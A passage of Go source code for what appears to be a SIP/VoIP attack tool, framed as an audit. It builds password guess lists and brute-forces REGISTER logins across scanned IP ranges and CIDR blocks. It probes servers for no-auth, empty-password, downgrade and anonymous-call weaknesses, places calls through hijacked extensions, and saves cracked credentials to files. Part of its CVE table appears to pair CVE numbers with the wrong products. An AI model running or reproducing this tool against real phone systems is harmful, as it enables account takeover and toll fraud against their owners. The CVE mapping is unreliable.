		fmt.Sprintf("%d", n-1),
		ext+"2024",
		ext+"2025",
		ext+"2026",
		"2024"+ext,
		"2025"+ext,
		"2026"+ext,
		ext+"abc",
		ext+"pass",
		"p@ss"+ext,
		ext+"!@#",
	)

	if len(ext) >= 2 {
		patterns = append(patterns, ext+ext[:2])
		patterns = append(patterns, ext[len(ext)-2:]+ext)
	}

	// Leet speak
	replacer := strings.NewReplacer("a", "@", "e", "3", "i", "1", "o", "0", "s", "$")
	patterns = append(patterns, replacer.Replace(ext))

	return patterns
}

// generateKeyboardPatterns produces common keyboard-walk passwords
func generateKeyboardPatterns() []string {
	return []string{
		"qwerty", "qwerty123", "1qaz2wsx", "qazwsx",
		"zxcvbn", "asdfgh", "123qwe", "1q2w3e4r",
		"qwertyuiop", "asdfghjkl", "zxcvbnm",
		"1qazxsw2", "!@#$%", "q1w2e3r4",
	}
}

// generateDatePatterns produces date-based passwords
func generateDatePatterns(ext string) []string {
	var patterns []string
	years := []string{"2020", "2021", "2022", "2023", "2024", "2025", "2026"}
	months := []string{"01", "06", "09", "12"}

	for _, y := range years {
		patterns = append(patterns, ext+y, y+ext, y)
		for _, m := range months {
			patterns = append(patterns, ext+y+m, y+m)
		}
	}
	return patterns
}

// generateLeakedPasswordPatterns uses patterns commonly found in leaked
// password databases — these are statistical patterns, not actual leaked data
func generateLeakedPasswordPatterns(ext string) []string {
	// Top patterns observed in public breach statistics
	commonBases := []string{
		"password", "123456", "12345678", "qwerty", "abc123",
		"monkey", "master", "dragon", "111111", "baseball",
		"iloveyou", "trustno1", "sunshine", "princess", "football",
		"shadow", "superman", "michael", "ninja", "mustang",
	}

	var patterns []string
	for _, base := range commonBases {
		patterns = append(patterns, base)
		patterns = append(patterns, base+"1")
		patterns = append(patterns, base+"123")
		patterns = append(patterns, base+"!")
		patterns = append(patterns, strings.Title(base))
		patterns = append(patterns, strings.ToUpper(base))
	}

	// Combine with extension
	for _, base := range commonBases[:5] {
		patterns = append(patterns, ext+base, base+ext)
	}

	return patterns
}

// loadWordlist loads a user-supplied wordlist file
func loadWordlist(filename string) []string {
	if filename == "" {
		return nil
	}
	f, err := os.Open(filename)
	if err != nil {
		return nil
	}
	defer f.Close()

	var words []string
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line != "" && !strings.HasPrefix(line, "#") {
			words = append(words, line)
		}
	}
	return words
}

func reverseString(s string) string {
	runes := []rune(s)
	for i, j := 0, len(runes)-1; i < j; i, j = i+1, j-1 {
		runes[i], runes[j] = runes[j], runes[i]
	}
	return string(runes)
}

func dedup(items []string) []string {
	seen := make(map[string]bool)
	var result []string
	for _, item := range items {
		if !seen[item] {
			seen[item] = true
			result = append(result, item)
		}
	}
	return result
}

// ============================================================================
// 7. VULNERABILITY ENGINE — 10 Checks
// ============================================================================

type VulnResult struct {
	Server   string
	Port     int
	VulnType string
	Severity string
	Details  string
}

type VulnEngine struct {
	host     string
	port     int
	protocol string
	timeout  time.Duration
}

func NewVulnEngine(host string, port int, protocol string) *VulnEngine {
	return &VulnEngine{
		host:     host,
		port:     port,
		protocol: protocol,
		timeout:  time.Duration(globalConfig.Timeout) * time.Second,
	}
}

// V1: No Authentication Required
func (v *VulnEngine) checkNoAuth(ext string) *VulnResult {
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Contact:    fmt.Sprintf("<sip:%s@0.0.0.0:5060>", ext),
		Headers:    map[string]string{"Expires": "3600"},
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	if err := transport.Send(buildSIPRequest(req)); err != nil {
		return nil
	}

	raw, err := transport.Receive(v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)
	if resp.StatusCode == 200 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "NO_AUTH",
			Severity: "CRITICAL",
			Details:  fmt.Sprintf("Extension %s accepts REGISTER without authentication", ext),
		}
	}
	return nil
}

// V2: Empty Password
func (v *VulnEngine) checkEmptyPassword(ext string, challenge *DigestChallenge) *VulnResult {
	if challenge == nil {
		return nil
	}
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
	authHeader := buildAuthHeader(challenge, ext, "", "REGISTER", uri)

	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Contact:    fmt.Sprintf("<sip:%s@0.0.0.0:5060>", ext),
		Headers: map[string]string{
			"Authorization": authHeader,
			"Expires":       "3600",
		},
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	if err := transport.Send(buildSIPRequest(req)); err != nil {
		return nil
	}

	raw, err := transport.Receive(v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)
	if resp.StatusCode == 200 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "EMPTY_PASS",
			Severity: "HIGH",
			Details:  fmt.Sprintf("Extension %s accepts empty password", ext),
		}
	}
	return nil
}

// V4: Static Nonce Detection
func (v *VulnEngine) checkStaticNonce() *VulnResult {
	var nonces []string

	for i := 0; i < 3; i++ {
		transport, err := createTransport(v.host, v.port, v.protocol)
		if err != nil {
			return nil
		}

		uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
		req := &SIPRequest{
			Method:     "REGISTER",
			RequestURI: uri,
			From:       fmt.Sprintf("<sip:test@%s>;tag=%s", v.host, generateTag()),
			To:         fmt.Sprintf("<sip:test@%s>", v.host),
		}
		req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
			strings.ToUpper(transport.Protocol()), generateBranch())

		_ = transport.Send(buildSIPRequest(req))
		raw, err := transport.Receive(v.timeout)
		transport.Close()

		if err != nil {
			continue
		}
		resp := parseSIPResponse(raw)
		if resp.WWWAuth != nil && resp.WWWAuth.Nonce != "" {
			nonces = append(nonces, resp.WWWAuth.Nonce)
		}
		time.Sleep(500 * time.Millisecond)
	}

	if len(nonces) >= 3 && nonces[0] == nonces[1] && nonces[1] == nonces[2] {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "STATIC_NONCE",
			Severity: "MEDIUM",
			Details:  "Server uses static nonce — enables replay/offline attacks",
		}
	}
	return nil
}

// V5: Algorithm Downgrade
func (v *VulnEngine) checkAlgoDowngrade(ext string, challenge *DigestChallenge) *VulnResult {
	if challenge == nil || strings.ToUpper(challenge.Algorithm) != "SHA-256" {
		return nil
	}
	// Force MD5
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	forcedChallenge := *challenge
	forcedChallenge.Algorithm = "MD5"

	uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
	authHeader := buildAuthHeader(&forcedChallenge, ext, "test", "REGISTER", uri)

	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Headers: map[string]string{
			"Authorization": authHeader,
		},
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	_ = transport.Send(buildSIPRequest(req))
	raw, err := transport.Receive(v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)
	// If server didn't reject MD5, it accepted downgrade
	if resp.StatusCode != 403 && resp.StatusCode != 400 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "ALGO_DOWNGRADE",
			Severity: "MEDIUM",
			Details:  "Server accepts MD5 when SHA-256 is offered",
		}
	}
	return nil
}

// V6: QOP Bypass
func (v *VulnEngine) checkQOPBypass(ext string, challenge *DigestChallenge) *VulnResult {
	if challenge == nil || challenge.QOP == "" {
		return nil
	}
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	// Build auth without QOP
	noQopChallenge := *challenge
	noQopChallenge.QOP = ""

	uri := fmt.Sprintf("sip:%s:%d", v.host, v.port)
	authHeader := buildAuthHeader(&noQopChallenge, ext, "test", "REGISTER", uri)

	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, v.host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Headers: map[string]string{
			"Authorization": authHeader,
		},
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	_ = transport.Send(buildSIPRequest(req))
	raw, err := transport.Receive(v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)
	if resp.StatusCode != 403 && resp.StatusCode != 400 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "QOP_BYPASS",
			Severity: "MEDIUM",
			Details:  "Server accepts auth without QOP when QOP is required",
		}
	}
	return nil
}

// V7: Anonymous INVITE
func (v *VulnEngine) checkAnonInvite(ext string) *VulnResult {
	transport, err := createTransport(v.host, v.port, v.protocol)
	if err != nil {
		return nil
	}
	defer transport.Close()

	uri := fmt.Sprintf("sip:%s@%s:%d", ext, v.host, v.port)
	callID := generateCallID()
	req := &SIPRequest{
		Method:     "INVITE",
		RequestURI: uri,
		CallID:     callID,
		From:       fmt.Sprintf(`"Anonymous" <sip:anonymous@anonymous.invalid>;tag=%s`, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, v.host),
		Contact:    "<sip:anonymous@0.0.0.0:5060>",
		Headers: map[string]string{
			"Content-Type": "application/sdp",
		},
		Body: buildMinimalSDP(),
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	if err := transport.Send(buildSIPRequest(req)); err != nil {
		return nil
	}

	raw, err := transport.Receive(v.timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)

	// CANCEL immediately
	cancelReq := &SIPRequest{
		Method:     "CANCEL",
		RequestURI: uri,
		CallID:     callID,
		CSeq:       1,
		From:       req.From,
		To:         req.To,
	}
	cancelReq.Via = req.Via
	_ = transport.Send(buildSIPRequest(cancelReq))

	if resp.StatusCode == 100 || resp.StatusCode == 180 || resp.StatusCode == 183 {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "ANON_INVITE",
			Severity: "HIGH",
			Details:  fmt.Sprintf("Server allows anonymous calls to extension %s", ext),
		}
	}
	return nil
}

// V9: TLS Support Check
func (v *VulnEngine) checkTLSSupport() *VulnResult {
	tlsPort := 5061
	conn, err := tls.DialWithDialer(
		&net.Dialer{Timeout: 5 * time.Second},
		"tcp",
		fmt.Sprintf("%s:%d", v.host, tlsPort),
		&tls.Config{InsecureSkipVerify: true},
	)
	if err != nil {
		return &VulnResult{
			Server:   v.host,
			Port:     v.port,
			VulnType: "NO_TLS",
			Severity: "MEDIUM",
			Details:  "Server does not support TLS on port 5061",
		}
	}
	conn.Close()
	return nil
}

// V10: CVE Version Match
type CVECheck struct {
	Product  string
	Version  string
	CVE      string
	Severity string
}

var cveDatabase = []CVECheck{
	{"Asterisk", "18.10.0", "CVE-2022-26498", "CRITICAL"},
	{"Asterisk", "16.8.0", "CVE-2019-18610", "CRITICAL"},
	{"Asterisk", "18.15.0", "CVE-2022-42889", "HIGH"},
	{"FreeSWITCH", "1.10.7", "CVE-2021-37624", "HIGH"},
	{"Kamailio", "5.5.0", "CVE-2021-33554", "HIGH"},
	{"OpenSIPS", "3.1.7", "CVE-2021-37857", "MEDIUM"},
}

func (v *VulnEngine) checkCVE(banner string) []VulnResult {
	var results []VulnResult

	versionRe := regexp.MustCompile(`(\d+\.\d+\.?\d*)`)
	vMatch := versionRe.FindString(banner)
	if vMatch == "" {
		return nil
	}

	for _, cve := range cveDatabase {
		if strings.Contains(strings.ToLower(banner), strings.ToLower(cve.Product)) {
			if compareVersions(vMatch, cve.Version) < 0 {
				results = append(results, VulnResult{
					Server:   v.host,
					Port:     v.port,
					VulnType: cve.CVE,
					Severity: cve.Severity,
					Details:  fmt.Sprintf("%s %s is vulnerable to %s (fixed in %s)", cve.Product, vMatch, cve.CVE, cve.Version),
				})
			}
		}
	}
	return results
}

func compareVersions(a, b string) int {
	aParts := strings.Split(a, ".")
	bParts := strings.Split(b, ".")

	maxLen := len(aParts)
	if len(bParts) > maxLen {
		maxLen = len(bParts)
	}

	for i := 0; i < maxLen; i++ {
		var av, bv int
		if i < len(aParts) {
			av, _ = strconv.Atoi(aParts[i])
		}
		if i < len(bParts) {
			bv, _ = strconv.Atoi(bParts[i])
		}
		if av < bv {
			return -1
		}
		if av > bv {
			return 1
		}
	}
	return 0
}

// runVulnScan runs all vulnerability checks
func (v *VulnEngine) runVulnScan(ext string, challenge *DigestChallenge, banner string) []VulnResult {
	var results []VulnResult

	// V1: No Auth
	if r := v.checkNoAuth(ext); r != nil {
		results = append(results, *r)
	}

	// V2: Empty Password
	if r := v.checkEmptyPassword(ext, challenge); r != nil {
		results = append(results, *r)
	}

	// V4: Static Nonce
	if r := v.checkStaticNonce(); r != nil {
		results = append(results, *r)
	}

	// V5: Algorithm Downgrade
	if r := v.checkAlgoDowngrade(ext, challenge); r != nil {
		results = append(results, *r)
	}

	// V6: QOP Bypass
	if r := v.checkQOPBypass(ext, challenge); r != nil {
		results = append(results, *r)
	}

	// V7: Anonymous INVITE
	if r := v.checkAnonInvite(ext); r != nil {
		results = append(results, *r)
	}

	// V9: TLS Support
	if r := v.checkTLSSupport(); r != nil {
		results = append(results, *r)
	}

	// V10: CVE Match
	cveResults := v.checkCVE(banner)
	results = append(results, cveResults...)

	return results
}

// ============================================================================
// 8. EXPLOIT ENGINE — Registration + Credential Testing
// ============================================================================

type RegisteredSession struct {
	Server       string    `json:"server"`
	Port         int       `json:"port"`
	Extension    string    `json:"extension"`
	Username     string    `json:"username"`
	Password     string    `json:"password"`
	ExploitType  string    `json:"exploit_type"`
	Transport    string    `json:"transport"`
	Realm        string    `json:"realm"`
	RegisteredAt time.Time `json:"registered_at"`
}

func tryRegister(host string, port int, protocol, ext, username, password string) (*RegisteredSession, *DigestChallenge) {
	transport, err := createTransport(host, port, protocol)
	if err != nil {
		return nil, nil
	}
	defer transport.Close()

	timeout := time.Duration(globalConfig.Timeout) * time.Second
	uri := fmt.Sprintf("sip:%s:%d", host, port)

	// Step 1: Initial REGISTER (expect 401)
	req := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, host),
		Contact:    fmt.Sprintf("<sip:%s@0.0.0.0:5060>", ext),
		Headers:    map[string]string{"Expires": "3600"},
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	if err := transport.Send(buildSIPRequest(req)); err != nil {
		return nil, nil
	}

	raw, err := transport.Receive(timeout)
	if err != nil {
		return nil, nil
	}

	resp := parseSIPResponse(raw)

	// If 200 OK without auth → NO_AUTH exploit
	if resp.StatusCode == 200 {
		return &RegisteredSession{
			Server:       host,
			Port:         port,
			Extension:    ext,
			Username:     username,
			Password:     "",
			ExploitType:  "no_auth",
			Transport:    transport.Protocol(),
			RegisteredAt: time.Now(),
		}, nil
	}

	if resp.StatusCode != 401 && resp.StatusCode != 407 {
		return nil, nil
	}

	if resp.WWWAuth == nil {
		return nil, nil
	}

	challenge := resp.WWWAuth

	// Step 2: REGISTER with credentials
	transport2, err := createTransport(host, port, protocol)
	if err != nil {
		return nil, challenge
	}
	defer transport2.Close()

	authHeader := buildAuthHeader(challenge, username, password, "REGISTER", uri)
	authKey := "Authorization"
	if resp.StatusCode == 407 {
		authKey = "Proxy-Authorization"
	}

	req2 := &SIPRequest{
		Method:     "REGISTER",
		RequestURI: uri,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", ext, host, generateTag()),
		To:         fmt.Sprintf("<sip:%s@%s>", ext, host),
		Contact:    fmt.Sprintf("<sip:%s@0.0.0.0:5060>", ext),
		CSeq:       2,
		Headers: map[string]string{
			authKey:   authHeader,
			"Expires": "3600",
		},
	}
	req2.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport2.Protocol()), generateBranch())

	if err := transport2.Send(buildSIPRequest(req2)); err != nil {
		return nil, challenge
	}

	raw2, err := transport2.Receive(timeout)
	if err != nil {
		return nil, challenge
	}

	resp2 := parseSIPResponse(raw2)
	if resp2.StatusCode == 200 {
		exploitType := "default_cred"
		if password == "" {
			exploitType = "empty_pass"
		}
		return &RegisteredSession{
			Server:       host,
			Port:         port,
			Extension:    ext,
			Username:     username,
			Password:     password,
			ExploitType:  exploitType,
			Transport:    transport2.Protocol(),
			Realm:        challenge.Realm,
			RegisteredAt: time.Now(),
		}, challenge
	}

	return nil, challenge
}

// ============================================================================
// 9. CALL TEST ENGINE
// ============================================================================

type CallTestResult struct {
	Session     RegisteredSession
	Destination string
	StatusCode  int
	Reason      string
	Success     bool
}

func placeTestCall(session *RegisteredSession, destination string) *CallTestResult {
	transport, err := createTransport(session.Server, session.Port, session.Transport)
	if err != nil {
		return nil
	}
	defer transport.Close()

	timeout := time.Duration(globalConfig.Timeout) * time.Second
	uri := fmt.Sprintf("sip:%s@%s:%d", destination, session.Server, session.Port)
	callID := generateCallID()
	fromTag := generateTag()

	req := &SIPRequest{
		Method:     "INVITE",
		RequestURI: uri,
		CallID:     callID,
		From:       fmt.Sprintf("<sip:%s@%s>;tag=%s", session.Extension, session.Server, fromTag),
		To:         fmt.Sprintf("<sip:%s@%s>", destination, session.Server),
		Contact:    fmt.Sprintf("<sip:%s@0.0.0.0:5060>", session.Extension),
		Headers: map[string]string{
			"Content-Type": "application/sdp",
		},
		Body: buildMinimalSDP(),
	}
	req.Via = fmt.Sprintf("SIP/2.0/%s 0.0.0.0:5060;branch=%s;rport",
		strings.ToUpper(transport.Protocol()), generateBranch())

	// If we have credentials, add auth
	if session.Password != "" && session.Realm != "" {
		challenge := &DigestChallenge{
			Realm:     session.Realm,
			Nonce:     randomHex(16),
			Algorithm: "MD5",
			QOP:       "auth",
		}
		authHeader := buildAuthHeader(challenge, session.Username, session.Password, "INVITE", uri)
		req.Headers["Authorization"] = authHeader
	}

	if err := transport.Send(buildSIPRequest(req)); err != nil {
		return nil
	}

	raw, err := transport.Receive(timeout)
	if err != nil {
		return nil
	}

	resp := parseSIPResponse(raw)

	// Always CANCEL
	cancelReq := &SIPRequest{
		Method:     "CANCEL",
		RequestURI: uri,
		CallID:     callID,
		CSeq:       1,
		From:       req.From,
		To:         req.To,
	}
	cancelReq.Via = req.Via
	_ = transport.Send(buildSIPRequest(cancelReq))

	result := &CallTestResult{
		Session:     *session,
		Destination: destination,
		StatusCode:  resp.StatusCode,
		Reason:      resp.Reason,
	}

	switch resp.StatusCode {
	case 100, 180, 183, 486:
		result.Success = true
	default:
		result.Success = false
	}

	return result
}

func buildMinimalSDP() string {
	return "v=0\r\n" +
		"o=sipcheck 0 0 IN IP4 0.0.0.0\r\n" +
		"s=SipCeo\r\n" +
		"c=IN IP4 0.0.0.0\r\n" +
		"t=0 0\r\n" +
		"m=audio 8000 RTP/AVP 0 8 101\r\n" +
		"a=rtpmap:0 PCMU/8000\r\n" +
		"a=rtpmap:8 PCMA/8000\r\n" +
		"a=rtpmap:101 telephone-event/8000\r\n"
}

// ============================================================================
// 10. ADAPTIVE RATE CONTROLLER
// ============================================================================

type RateController struct {
	delay          time.Duration
	consecutive429 int
	mu             sync.Mutex
}

func NewRateController() *RateController {
	return &RateController{
		delay: 10 * time.Millisecond,
	}
}

func (r *RateController) adjust(statusCode int) {
	r.mu.Lock()
	defer r.mu.Unlock()

	switch statusCode {
	case 429, 503:
		r.consecutive429++
		r.delay *= 2
		if r.delay > 2*time.Second {
			r.delay = 2 * time.Second
		}
	case 200, 401, 403, 404:
		r.consecutive429 = 0
		if r.delay > 10*time.Millisecond {
			r.delay -= 5 * time.Millisecond
		}
	}
}

// ============================================================================
// 11. TARGET PARSING (IP, CIDR, Range, Domain)
// ============================================================================

type Target struct {
	Host     string
	Port     int
	Protocol string
}

func parseTargets(filename string) ([]Target, error) {
	f, err := os.Open(filename)
	if err != nil {
		return nil, fmt.Errorf("open targets file: %w", err)
	}
	defer f.Close()

	var targets []Target
	scanner := bufio.NewScanner(f)

	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}

		parsed := parseSingleTarget(line)
		targets = append(targets, parsed...)
	}

	return targets, scanner.Err()
}

func parseSingleTarget(line string) []Target {
	// Remove comments
	if idx := strings.Index(line, "#"); idx >= 0 {
		line = strings.TrimSpace(line[:idx])
	}

	// Check for CIDR: 192.168.1.0/24:5060
	if strings.Contains(line, "/") {
		return parseCIDR(line)
	}

	// Check for range: 192.168.1.1-50:5060
	if matched, _ := regexp.MatchString(`\d+-\d+`, line); matched {
		return parseRange(line)
	}

	// Regular target: host:port or host:port:protocol or domain
	parts := strings.Split(line, ":")
	host := parts[0]
	port := 5060
	protocol := globalConfig.Transport

	if len(parts) >= 2 {
		if p, err := strconv.Atoi(parts[1]); err == nil {
			port = p
		}
	}
	if len(parts) >= 3 {
		protocol = strings.ToLower(parts[2])
	}

	// Check if it's a domain (no dots = likely domain for SRV)
	if net.ParseIP(host) == nil && !strings.Contains(host, "-") {
		srvTargets := discoverSRV(host)
		if len(srvTargets) > 0 {
			return srvTargets
		}
	}

	return []Target{{Host: host, Port: port, Protocol: protocol}}
}

func parseCIDR(line string) []Target {
	parts := strings.Split(line, ":")
	cidr := parts[0]
	port := 5060
	if len(parts) >= 2 {
		port, _ = strconv.Atoi(parts[1])
	}

	_, network, err := net.ParseCIDR(cidr)
	if err != nil {
		return nil
	}

	var targets []Target
	for ip := network.IP.Mask(network.Mask); network.Contains(ip); incrementIP(ip) {
		targets = append(targets, Target{
			Host:     ip.String(),
			Port:     port,
			Protocol: globalConfig.Transport,
		})
	}

	// Remove network and broadcast addresses
	if len(targets) > 2 {
		targets = targets[1 : len(targets)-1]
	}

	return targets
}

func parseRange(line string) []Target {
	// 192.168.1.1-50:5060
	re := regexp.MustCompile(`(\d+\.\d+\.\d+\.)(\d+)-(\d+):?(\d*)`)
	m := re.FindStringSubmatch(line)
	if len(m) < 4 {
		return nil
	}

	prefix := m[1]
	start, _ := strconv.Atoi(m[2])
	end, _ := strconv.Atoi(m[3])
	port := 5060
	if len(m) >= 5 && m[4] != "" {
		port, _ = strconv.Atoi(m[4])
	}

	var targets []Target
	for i := start; i <= end; i++ {
		targets = append(targets, Target{
			Host:     fmt.Sprintf("%s%d", prefix, i),
			Port:     port,
			Protocol: globalConfig.Transport,
		})
	}
	return targets
}

func incrementIP(ip net.IP) {
	for j := len(ip) - 1; j >= 0; j-- {
		ip[j]++
		if ip[j] > 0 {
			break
		}
	}
}

// ============================================================================
// 12. RESULT CLASSIFIER + OUTPUT FILES
// ============================================================================

type AuditResult struct {
	Target      Target
	Discovery   *DiscoveryResult
	Extensions  []EnumResult
	Sessions    []RegisteredSession
	CallResults []CallTestResult
	Vulns       []VulnResult
}

func saveRegisteredSessions(sessions []RegisteredSession) {
	f, err := os.OpenFile("registered_sessions.txt", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for _, s := range sessions {
		fmt.Fprintf(f, "%s:%d:%s:%s:%s:%s\n",
			s.Server, s.Port, s.Extension, s.Password, s.ExploitType, s.Transport)
	}
}

func saveCallResults(results []CallTestResult) {
	f, err := os.OpenFile("call_results.txt", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for _, r := range results {
		fmt.Fprintf(f, "%s:%d:%s:%s:%d:%s\n",
			r.Session.Server, r.Session.Port, r.Session.Extension,
			r.Destination, r.StatusCode, r.Reason)
	}
}

func saveVulnerabilities(vulns []VulnResult) {
	f, err := os.OpenFile("vulnerabilities.txt", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for _, v := range vulns {
		fmt.Fprintf(f, "%s:%d:%s:%s\n", v.Server, v.Port, v.VulnType, v.Severity)
	}
}

func saveEnumeratedExtensions(host string, port int, results []EnumResult) {
	f, err := os.OpenFile("enumerated_extensions.txt", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for _, r := range results {
		if r.Status == "EXISTS" || r.Status == "OPEN" {
			fmt.Fprintf(f, "%s:%d:%s:%.2f:%s\n",
				host, port, r.Extension, r.Confidence, strings.Join(r.Methods, "+"))
		}
	}
}

// ============================================================================
// 13. WORKER POOL + MAIN AUDIT LOGIC
// ============================================================================

// Global stats
var stats struct {
	extensionsFound  int64
	registered       int64
	callsSuccessful  int64
	vulnsFound       int64
	totalTargets     int64
	processedTargets int64
}

// SSE event channel for WebUI
var sseChannel = make(chan SSEEvent, 1000)

type SSEEvent struct {
	Type    string `json:"type"`
	Message string `json:"message"`
	Data    string `json:"data,omitempty"`
}

func emitSSE(eventType, message string) {
	select {
	case sseChannel <- SSEEvent{Type: eventType, Message: message}:
	default:
		// Channel full, skip
	}
}

func auditTarget(target Target) *AuditResult {
	result := &AuditResult{Target: target}

	emitSSE("info", fmt.Sprintf("[*] Scanning %s:%d (%s)", target.Host, target.Port, target.Protocol))

	// Phase 1: Discovery
	discovery, err := discoverServer(target.Host, target.Port, target.Protocol)
	if err != nil {
		emitSSE("error", fmt.Sprintf("[!] Cannot reach %s:%d: %s", target.Host, target.Port, err))
		return result
	}
	result.Discovery = discovery
	emitSSE("info", fmt.Sprintf("[+] Server: %s (%s)", discovery.ServerBanner, discovery.ServerType))

	// Determine extension range
	extFrom := globalConfig.ExtRangeFrom
	extTo := globalConfig.ExtRangeTo
	if extFrom == 0 {
		extFrom = discovery.Profile.Range[0]
	}
	if extTo == 0 {
		extTo = discovery.Profile.Range[1]
	}

	mode := globalConfig.Mode

	// Phase 2: Enumeration
	if mode == "full" || mode == "enumerate" {
		emitSSE("info", fmt.Sprintf("[*] Enumerating extensions %d-%d", extFrom, extTo))

		enumEngine := NewEnumEngine(target.Host, target.Port, target.Protocol)
		for ext := extFrom; ext <= extTo; ext++ {
			extStr := strconv.Itoa(ext)
			enumResult := enumEngine.enumerateExtension(extStr)

			if enumResult.Status == "EXISTS" || enumResult.Status == "OPEN" {
				result.Extensions = append(result.Extensions, enumResult)
				atomic.AddInt64(&stats.extensionsFound, 1)

				tag := "[FOUND]"
				if enumResult.Status == "OPEN" {
					tag = "[OPEN]"
				}
				emitSSE("found", fmt.Sprintf("%s Extension %s (confidence: %.0f%%, methods: %s)",
					tag, extStr, enumResult.Confidence*100, strings.Join(enumResult.Methods, "+")))
			}
		}

		saveEnumeratedExtensions(target.Host, target.Port, result.Extensions)
	}

	if mode == "enumerate" {
		return result
	}

	// Phase 3: Credential Testing
	if mode == "full" || mode == "crack" {
		var extensionsToTest []string
		if mode == "crack" {
			// In crack-only mode, test the full range
			for ext := extFrom; ext <= extTo; ext++ {
				extensionsToTest = append(extensionsToTest, strconv.Itoa(ext))
			}
		} else {
			for _, er := range result.Extensions {
				extensionsToTest = append(extensionsToTest, er.Extension)
			}
		}

		// Load user wordlist
		userWordlist := loadWordlist(globalConfig.WordlistFile)

		for _, ext := range extensionsToTest {
			usernames := generateUsernames(ext)
			passwords := generatePasswords(ext, discovery.ServerType)
			if len(userWordlist) > 0 {
				passwords = append(passwords, userWordlist...)
			}

			found := false
			for _, user := range usernames {
				if found {
					break
				}
				for _, pass := range passwords {
					session, challenge := tryRegister(target.Host, target.Port, target.Protocol, ext, user, pass)
					if session != nil {
						result.Sessions = append(result.Sessions, *session)
						atomic.AddInt64(&stats.registered, 1)

						emitSSE("success", fmt.Sprintf("[REGISTERED] %s:%d ext=%s user=%s pass=%s exploit=%s",
							target.Host, target.Port, ext, user, pass, session.ExploitType))

						// Test call if configured
						if globalConfig.TestCallNumber != "" {
							callResult := placeTestCall(session, globalConfig.TestCallNumber)
							if callResult != nil {
								result.CallResults = append(result.CallResults, *callResult)
								if callResult.Success {
									atomic.AddInt64(&stats.callsSuccessful, 1)
									emitSSE("call", fmt.Sprintf("[CALL_OK] %s→%s status=%d %s",
										ext, globalConfig.TestCallNumber, callResult.StatusCode, callResult.Reason))
								}
							}
						}

						found = true
						break
					}

					// Run vuln checks with the challenge we got
					if challenge != nil && len(result.Vulns) == 0 {
						vulnEngine := NewVulnEngine(target.Host, target.Port, target.Protocol)
						vulns := vulnEngine.runVulnScan(ext, challenge, discovery.ServerBanner)
